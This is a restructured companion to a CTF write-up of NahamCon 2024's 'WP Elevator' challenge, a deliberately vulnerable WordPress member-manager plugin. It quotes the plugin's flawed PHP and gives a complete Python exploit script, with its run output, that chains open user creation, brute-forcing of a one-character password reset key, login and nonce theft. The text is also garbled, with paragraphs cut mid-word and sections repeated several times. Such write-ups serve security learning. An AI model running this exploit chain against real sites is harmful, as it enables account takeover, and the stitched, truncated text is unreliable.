# WP Elevator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3C515A71D2143A03`
> Repository: siunam321/CTF-Writeups
> Original path: NahamCon-CTF-2024/Sponsorship/WP-Elevator/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-CTF-2024/Sponsorship/WP-Elevator/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** NahamCon CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam, @jose.fk 494 solves / 36 points Author: Patchstack Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Solved by: @siunam, @jose.fk 494 solves / 36 points Author: Patchstack Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for WP Elevator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- WordPress REST API & AJAX Action
- Plugin REST API & AJAX Actions
- Exploitation

## Tools

python, file, docker, dig

## Phases

### enumeration: Enumeration

Index page: In here, it's just a default WordPress template. There's not much we can do in here. In the challenge's description, it says there's an authorization plugin. Let's read the plugin source code! In this challenge, we can download a file: After reading the plugin source code, we can have the following findings: 1. the plugin name is called "Patchstack Member Manager"; 2. the main logic of the plugin is at challenge-custom/p-member-manager/p-member-manager.php, other files were just Word

```bash
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Sponsorship/WP-Elevator)-[2024.05.27|16:03:40(HKT)]
└> file attachment.zip
attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Sponsorship/WP-Elevator)-[2024.05.27|16:03:42(HKT)]
└> unzip attachment.zip
Archive:  attachment.zip
   creating: challenge-custom/
  inflating: challenge-custom/flag.txt
   creating: challenge-custom/p-member-manager/
  inflating: challenge-custom/p-member-manager/LICENSE.txt
  inflating: challenge-custom/p-member-manager/README.txt
   creating: challenge-custom/p-member-manager/admin/
  inflating: challenge-custom/p-member-manager/admin/class-p-member-manager-admin.php
   creating: challenge-custom/p-member-manager/admin/css/
  inflating: challenge-custom/p-member-manager/admin/css/p-member-manager-admin.css
  inflating: challenge-custom/p-member-manager/admin/index.php
   creating: challenge-custom/p-member-manager/admin/js/
  inflating: challenge-custom/p-member-manager/admin/js/p-member-manager-admin.js
   creating: challenge-custom/p-member-manager/admin/partials/
  inflating: challenge-custom/p-member-manager/admin/partials/p-member-manager-admin-display.php
   creating: challenge-custom/p-member-manager/includes/
  inflating: challenge-custom/p-member-manager/includes/class-p-member-manager-activator.php
  inflating: challenge-custom/p-member-manager/includes/class-p-member-manager-deactivator.php
  inflating: challenge-custom/p-member-manager/includes/class-p-member-manager-i18n.php
  inflating: challenge-custom/p-member-manager/includes/class-p-member-manager-loader.php
  inflating: challenge-custom/p-member-manager/includes/class-p-member-manager.php
  inflating: challenge-custom/p-member-manager/includes/index.php
  inflating: challenge-custom/p-member-manager/index.php
   creating: challenge-custom/p-member-manager/languages/
  inflating: challenge-custom/p-member-manager/languages/p-member-manager.pot
  inflating: challenge-custom/p-member-manager/p-member-manager.php
   creating: challenge-custom/p-member-manager/public/
  inflating: challenge-custom/p-member-manager/public/class-p-member-manager-public.php
   creating: challenge-custom/p-member-manager/public/css/
  inflating: challenge-custom/p-member-manager/public/css/p-member-manager-public.css
  inflating: challenge-custom/p-member-manager/public/index.php
   creating: challenge-custom/p-member-manager/public/js/
  inflating: challenge-custom/p-member-manager/public/js/p-member-manager-public.js
   creating: challenge-custom/p-member-manager/public/partials/
  inflating: challenge-custom/p-member-manager/public/partials/p-member-manager-public-display.php
  inflating: challenge-custom/p-member-manager/uninstall.php
  inflating: deploy.sh
   creating: docker/
   creating: docker/wordpress/
   creating: docker/wordpress/toolbox/
  inflating: docker/wordpress/toolbox/Dockerfile
  inflating: docker/wordpress/toolbox/Makefile
  inflating:
```

### analysis: WordPress REST API & AJAX Action

In this plugin, it has: 1 REST API endpoint: The WordPress REST API provides an interface for applications to interact with your WordPress site by sending and receiving data as JSON (JavaScript Object Notation) objects.[...] Using the WordPress REST API you can create a plugin to provide an entirely new admin experience for WordPress, build a brand new interactive front-end experience, or bring your WordPress content into completely separate applications. - https://developer.wordpress.org/rest-a

**Expected:** [...]
add_action("rest_api_init", "register_user_creation_endpoint");

function register_user_creation_endpoint()
{
    register_rest_route("user/v1", "/create", [
        "methods" => "POST",
        "callback" => "create_user_via_api",
        "permission_callback" => "__return_true", // Allow anyone to access this endpoint
    ]);
}
[...]
function create_user_via_api($request)
{
    [...]
}
...
[...]
add_action("wp_ajax_reset_key", "reset_password_key_callback");
add_action("wp_ajax_nopriv_reset_key", "reset_password_key_callback");
[...]
add_action("wp_ajax_get_latest_posts", "get_latest_posts_callback");
[...]
add_action("wp_ajax_patchstack_flagger", "flagger_request_callback");
...
[...]
$action = $_REQUEST['action'];

if ( is_user_logged_in() ) {
    // If no action is registered, return a Bad Request response.
    if ( ! has_action( "<REDACTED_FLAG>" ) ) {
        wp_die( '0', 400 );
    }

    /**
     * Fires authenticated Ajax actions for logged-in users.
     *
     * The dynamic portion of the hook name, `$action`, refers
     * to the name of the Ajax action callback being fired.
     *
     * @since 2.1.0
     */
    do_action( "<REDACTED_FLAG>" );
} else {
    /

### analysis: Plugin REST API & AJAX Actions

First, where's our objective, the flag? In AJAX authenticated action patchstack_flagger, the callback function is flagger_request_callback: When we send AJAX action patchstack_flagger request with parameter nonce, it'll first sanitize and validate the nonce's value. If it's correct and we're role administrator OR subscriber, it'll send the flag to us! That being said, we'll need to be authenticated with role administrator OR subscriber! Wait... How can we get a valid nonce value? Luckily, AJAX a

**Expected:** [...]
function flagger_request_callback()
{
    // Validate nonce
    $nonce = isset($_REQUEST["nonce"])
        ? sanitize_text_field($_REQUEST["nonce"])
        : "";
    if (!wp_verify_nonce($nonce, "get_latest_posts_nonce")) {
        wp_send_json_error("Invalid nonce.");
        return;
    }
    $user = wp_get_current_user();
    $allowed_roles = ["administrator", "subscriber"];
    if (array_intersect($allowed_roles, $user->roles)) {
        $value = file_get_contents('/flag.txt');
        wp_send_json_success(["value" => $value]);
    } else {
        wp_send_json_error("Missing permission.");
    }
}
[...]
...
[...]
add_action("wp_ajax_get_latest_posts", "get_latest_posts_callback");

function get_latest_posts_callback()
{
    // Check if the current user has the subscriber role
    if (!current_user_can("subscriber")) {
        wp_send_json_error("Unauthorized access.");
        return;
    }

    // Generate nonce
    $nonce = wp_create_nonce("get_latest_posts_nonce");

    // Get latest 5 posts
    $args = [
        "posts_per_page" => 5,
        "post_status" => "publish",
        "orderby" => "date",
        "order" => "DESC",
    ];

    $latest_posts = get_posts($ar

### exploitation: Exploitation

Let's put everything back together! To get the flag, we need to: 1. Create a new user with subscriber role at REST API endpoint POST /wp-json/user/v1/create 2. Generate a very weak password reset activation key for our new user at AJAX unauthenticated action reset_key 3. Reset our new user's password via /wp-login.php?action=rp 4. Get a valid nonce via AJAX authenticated action get_latest_posts 5. Get the flag via AJAX authentication action patchstack_flagger with the valid nonce To test the abo

Documented artifact:
WORDPRESS_WEBSITE_URL="http://localhost:8686"
WORDPRESS_WEBSITE_URL_WITHOUT_HTTP="localhost:8686"

**Expected:** ┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Sponsorship/WP-Elevator)-[2024.05.28|18:04:33(HKT)]
└> python3 solve.py
[*] Creating a new user...
[+] Created a new user. Username: lfylselqcx, user ID: 2
[*] Generating a password reset activation key for user "lfylselqcx"...
[+] Generated a password reset activation key for user "lfylselqcx"
[*] Resetting password for user "lfylselqcx"...
[*] Trying key "a"...
[*] Trying key "b"...
[...]
[*] Trying key "A"...
[*] Trying key "B"...
[*] Trying key "C"...
[+] Found the correct password reset activation key "C"!
[+] User lfylselqcx's password has been reset to "moyuhpgxzz"
[*] Logging in as user "lfylselqcx"...
[+] Logged in as user "lfylselqcx"
[*] Getting a valid nonce...
[+] Valid nonce: "415a04ae4b"
[*] Getting the flag with nonce "415a04ae4b"...
[+] We got the flag: "<REDACTED_FLAG>"

### exploitation: Exploitation (command 2)

Let's put everything back together! To get the flag, we need to: 1. Create a new user with subscriber role at REST API endpoint POST /wp-json/user/v1/create 2. Generate a very weak password reset activation key for our new user at AJAX unauthenticated action reset_key 3. Reset our new user's password via /wp-login.php?action=rp 4. Get a valid nonce via AJAX authenticated action get_latest_posts 5. Get the flag via AJAX authentication action patchstack_flagger with the valid nonce To test the abo

```bash
┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Sponsorship/WP-Elevator)-[2024.05.28|15:43:12(HKT)]
└> docker-compose -f 'docker-compose.yml' up -d --build
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Sponsorship/WP-Elevator)-[2024.05.28|18:04:33(HKT)]
└> python3 solve.py
[*] Creating a new user...
[+] Created a new user. Username: lfylselqcx, user ID: 2
[*] Generating a password reset activation key for user "lfylselqcx"...
[+] Generated a password reset activation key for user "lfylselqcx"
[*] Resetting password for user "lfylselqcx"...
[*] Trying key "a"...
[*] Trying key "b"...
[...]
[*] Trying key "A"...
[*] Trying key "B"...
[*] Trying key "C"...
[+] Found the correct password reset activation key "C"!
[+] User lfylselqcx's password has been reset to "moyuhpgxzz"
[*] Logging in as user "lfylselqcx"...
[+] Logged in as user "lfylselqcx"
[*] Getting a valid nonce...
[+] Valid nonce: "415a04ae4b"
[*] Getting the flag with nonce "415a04ae4b"...
[+] We got the flag: "<REDACTED_FLAG>"

### exploitation: Exploitation (command 3)

Let's put everything back together! To get the flag, we need to: 1. Create a new user with subscriber role at REST API endpoint POST /wp-json/user/v1/create 2. Generate a very weak password reset activation key for our new user at AJAX unauthenticated action reset_key 3. Reset our new user's password via /wp-login.php?action=rp 4. Get a valid nonce via AJAX authenticated action get_latest_posts 5. Get the flag via AJAX authentication action patchstack_flagger with the valid nonce To test the abo

```python
#!/usr/bin/env python3
import requests
import random
from string import ascii_lowercase

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.session = requests.Session()
        self.username = ''.join(random.choice(ascii_lowercase) for i in range(10)) # generate 10 characters random username
        self.email = ''.join(random.choice(ascii_lowercase) for i in range(10)) + '@test.local' # generate random email address
        self.password = ''.join(random.choice(ascii_lowercase) for i in range(10)) # generate 10 characters random password
        self.userId = int()
        self.nonce = str()
        self.CREATE_USER_REST_API_ENDPOINT = '/wp-json/user/v1/create'
        self.AJAX_ENDPOINT = '/wp-admin/admin-ajax.php'
        self.AJAX_ACTION_RESET_KEY = '?action=reset_key'
        self.AJAX_ACTION_GET_LATEST_POSTS = '?action=get_latest_posts'
        self.AJAX_ACTION_PATCHSTACK_FLAGGER = '?action=patchstack_flagger'
        self.PARAMETER_RESET_PASSWORD_ACTION = '?action=rp'
        self.LOGIN_PAGE_ENDPOINT = '/wp-login.php'
        self.LOGIN_PAGE_ENDPOINT_RESET_PASSWORD = f'{self.LOGIN_PAGE_ENDPOINT}{self.PARAMETER_RESET_PASSWORD_ACTION}'
        self.CHARACTER_SET = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'

    def createNewUser(self):
        print('[*] Creating a new user...')
        bodyData = {
            'username': self.username,
            'email': self.email
        }

        response = self.session.post(f'{self.baseUrl}{self.CREATE_USER_REST_API_ENDPOINT}', 
                          json=bodyData)
        self.userId = response.json()['user_id']
        print(f'[+] Created a new user. Username: {self.username}, user ID: {self.userId}')

    def generateActivationKey(self):
        print(f'[*] Generating a password reset activation key for user "{self.username}"...')
        bodyData = { 'user_id': str(self.userId) }

        self.session.post(f'{self.baseUrl}{self.AJAX_ENDPOINT}{self.AJAX_ACTION_RESET_KEY}', 
                          data=bodyData)
        print(f'[+] Generated a password reset activation key for user "{self.username}"')

    def resetPassword(self):
        print(f'[*] Resetting password for user "{self.username}"...')
        for key in self.CHARACTER_SET:
            print(f'[*] Trying key "{key}"...')
            getParameters = f'&login={self.username}&key={key}'
            self.session.get(f'{self.baseUrl}{self.LOGIN_PAGE_ENDPOINT_RESET_PASSWORD}{getParameters}')
            
            bodyData = {
                'pass1': self.password,
                'pass2': self.password,
                'rp_key': key
            }
            response = self.session.post(f'{self.baseUrl}{self.LOGIN_PAGE_ENDPOINT_RESET_PASSWORD}',
                              data=bodyData)
            isCorrectKey = True if 'Your password reset link appears to be invalid.' not in response.text else False
            if not isCorrectKey:
                continue

            print(f'[+] Found the correct password reset activation key "{key}"!')
            print(f'[+] User {self.username}\'s password has been reset to "{self.password}"')
            break

    def login(self):
        print(f'[*] Logging in as user "{self.username}"...')
        bodyData = {
            'log': self.username,
            'pwd': self.password
        }
        self.session.post(f'{self.baseUrl}{self.LOGIN_PAGE_ENDPOINT}',
                          data=bodyData)
        print(f'[+] Logged in as user "{self.username}"')

    def getValidNonce(self):
        print('[*] Getting a valid nonce...')
        response = self.session.get(f'{self.baseUrl}{self.AJAX_ENDPOINT}{self.AJAX_ACTION_GET_LATEST_POSTS}')
        self.nonce = response.json()['data']['nonce']

        print(f'[+] Valid nonce: "{self.nonce}"')

    def getFlag(self):
        print(f'[*] Getting the flag with nonce "{self.nonce}"...')
        nonceParameter = f'&nonce={self.nonce}'
        response = self.session.get(f'{self.baseUrl}{self.AJAX_ENDPOINT}{self.AJAX_ACTION_PATCHSTACK_FLAGGER}{nonceParameter}')

        flag = response.json()['data']['value']
        print(f'[+] We got the flag: "{flag}"')

    def solve(self):
        self.createNewUser()
        self.generateActivationKey()
        self.resetPassword()

        self.login()
        self.getValidNonce()
        self.getFlag()

if __name__ == '__main__':
    baseUrl = 'http://localhost:8686' # change this URL if needed
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/NahamCon-CTF-2024/Sponsorship/WP-Elevator)-[2024.05.28|18:04:33(HKT)]
└> python3 solve.py
[*] Creating a new user...
[+] Created a new user. Username: lfylselqcx, user ID: 2
[*] Generating a password reset activation key for user "lfylselqcx"...
[+] Generated a password reset activation key for user "lfylselqcx"
[*] Resetting password for user "lfylselqcx"...
[*] Trying key "a"...
[*] Trying key "b"...
[...]
[*] Trying key "A"...
[*] Trying key "B"...
[*] Trying key "C"...
[+] Found the correct password reset activation key "C"!
[+] User lfylselqcx's password has been reset to "moyuhpgxzz"
[*] Logging in as user "lfylselqcx"...
[+] Logged in as user "lfylselqcx"
[*] Getting a valid nonce...
[+] Valid nonce: "415a04ae4b"
[*] Getting the flag with nonce "415a04ae4b"...
[+] We got the flag: "<REDACTED_FLAG>"

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `NahamCon-CTF-2024/Sponsorship/WP-Elevator/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/NahamCon-CTF-2024/Sponsorship/WP-Elevator/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
